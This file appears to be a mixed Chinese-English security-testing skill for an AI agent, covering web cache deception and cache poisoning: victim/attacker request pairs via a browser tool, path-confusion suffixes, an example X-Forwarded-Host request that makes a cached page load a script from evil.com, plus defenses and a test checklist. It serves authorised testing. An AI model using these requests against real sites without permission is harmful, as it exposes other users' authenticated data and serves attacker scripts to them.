---
name: web-cache-deception
description: >-
  Web cache deception and poisoning playbook. Use when CDN, reverse proxy, or application caching may serve sensitive authenticated content to other users due to path confusion or cache key manipulation.
---
> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。具体缓存欺骗/投毒请求构造、路径混淆变体、Host 头投毒细节与真实案例见 `references/web_cache_deception_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 核心概念 · 路径归一化 · 防御 · 测试清单）。具体载荷/命令/利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：① **本质是"缓存键算错"**：代理按**完整 URL（含路径）**做键，而应用按**忽略路径部分**的规则决定返回什么，于是 `/account/profile/x.css` 命中了 `/account/profile` 的缓存。所以构造方向是**给敏感路径加后缀**。
> ② **构造三步**：
>    - 第一步：以**受害者身份**（`useBrowserSession:true`）请求带后缀的路径 → 看 `X-Cache: HIT` 是否已建立缓存；
>    - 第二步：切到**攻击者身份**（`session.load "B"` 后不带 Cookie）请求**同一路径** → 若命中缓存且返回了受害者的敏感内容，即为漏洞；
>    - 第三步：换后缀变体 `.css/.png/.jpg/.ico/.js/.json`、加 `?` 空参、加路径分隔符（`../`）看是否仍命中。
> ③ **判成功信号**：**攻击者（未认证/不同账号）拿到了受害者的数据**——这是唯一判据，不是"有 X-Cache: HIT"。
> ④ **配置层确认**：对比 `X-Cache`/`Age`/`Vary` 与实际 `Cookie` 头是否参与缓存键——`Vary` 缺 `Cookie` 是根因证据，记在报告里。
> ⑤ **失败换维度**：不命中时换**维度**：换静态资源类型 → 换是否走 CDN（判断依据看响应头 `Via`/`X-Cache`）→ 换是否需要 Cookie（有些站匿名也缓存敏感页，那本身就是问题）→ 换路径深度。
> ⑥ **红线**：只证明"能读到他人缓存内容"并记一个样例，**不得批量遍历他人数据**。


**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

# SKILL: Web Cache Deception — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Web cache deception and poisoning techniques. Covers path confusion attacks, CDN cache behavior exploitation, cache key manipulation, and the distinction between cache deception (steal data) and cache poisoning (serve malicious content). Presented by Omer Gil at Black Hat 2017 and significantly expanded since.

### 速查（基于原文）

- 触发关键词：CDN/反代缓存混淆、路径混淆、缓存键操控、缓存欺骗/投毒
- 核心检测（secbrowser 视角）：
  - 受害者视角（带登录态）：`repeater.send {"method":"GET","url":"https://target.com/account/profile/x.css","headers":{"Cookie":"session=VICTIM"},"useBrowserSession":true}`
  - 攻击者视角（无登录态）：同 URL 用 `repeater.send`（不带 Cookie）再发一次
  - 比对：第二次若 `X-Cache: HIT` 且含受害者认证内容 → 命中缓存欺骗
- 验证要点：
  - Identify CDN/cache layer (X-Cache, Age, Via headers)
  - Append .css/.js/.png to authenticated API endpoints
  - Check if response is cached (X-Cache: HIT on second request)
  - Test path separators: /x.css, ;.css, %2F.css
  - Test unkeyed headers: X-Forwarded-Host, X-Original-URL

## 1. CORE CONCEPTS

### Web Cache Deception (steal authenticated data)

The attacker tricks a victim into requesting their authenticated page at a URL that the cache considers static:

```
Victim visits: https://target.com/account/profile/nonexistent.css
→ Application ignores "nonexistent.css", serves /account/profile (with auth data)
→ CDN sees .css extension → caches the response
→ Attacker fetches: https://target.com/account/profile/nonexistent.css
→ CDN serves cached authenticated content → attacker reads victim's data
```

### Web Cache Poisoning (serve malicious content)

The attacker manipulates unkeyed request components (headers, cookies) to make the cache store a malicious response:

```
GET /page HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
→ Application generates: <script src="https://evil.com/js/app.js">
→ Cache stores this response
→ Normal users hit cache → load attacker's JavaScript
```
## 4. PATH NORMALIZATION DIFFERENCES

The key to cache deception: **CDN and application normalize paths differently**.

| Component | Behavior |
|---|---|
| CDN (Cloudflare, Akamai) | Caches based on full URL path including extension |
| Application (Rails, Django, Express) | May ignore trailing path segments or extensions |
| Reverse proxy (Nginx) | May strip or rewrite path before forwarding |

```text
# Application treats these as equivalent:
/account/profile
/account/profile/anything
/account/profile/x.css
/account/profile;.css

# CDN treats .css as cacheable static asset
→ Mismatch = vulnerability
```
## 6. DEFENSE

### For Cache Deception

- Cache only explicitly static paths (e.g., `/static/*`, `/assets/*`)
- Never cache based on file extension alone
- Set `Cache-Control: no-store, private` on authenticated endpoints
- Use `Vary: Cookie` to prevent cross-user cache hits

### For Cache Poisoning

- Include all reflected headers in cache key
- Validate and sanitize `X-Forwarded-*` headers
- Use `Cache-Control: no-cache` for dynamic content
- Strip unknown headers at CDN edge
## 6. TESTING CHECKLIST

```
□ Identify CDN/cache layer (X-Cache, Age, Via headers)
□ Append .css/.js/.png to authenticated API endpoints
□ Check if response is cached (X-Cache: HIT on second request)
□ Test path separators: /x.css, ;.css, %2F.css
□ Test unkeyed headers: X-Forwarded-Host, X-Original-URL
□ Verify Cache-Control headers on sensitive endpoints
□ Check Vary header presence
□ Test with and without authentication
```
> 具体缓存欺骗/投毒请求构造 / 路径混淆变体 / Host 投毒步骤见 `references/web_cache_deception_details.md`（需要时显式 Read）。
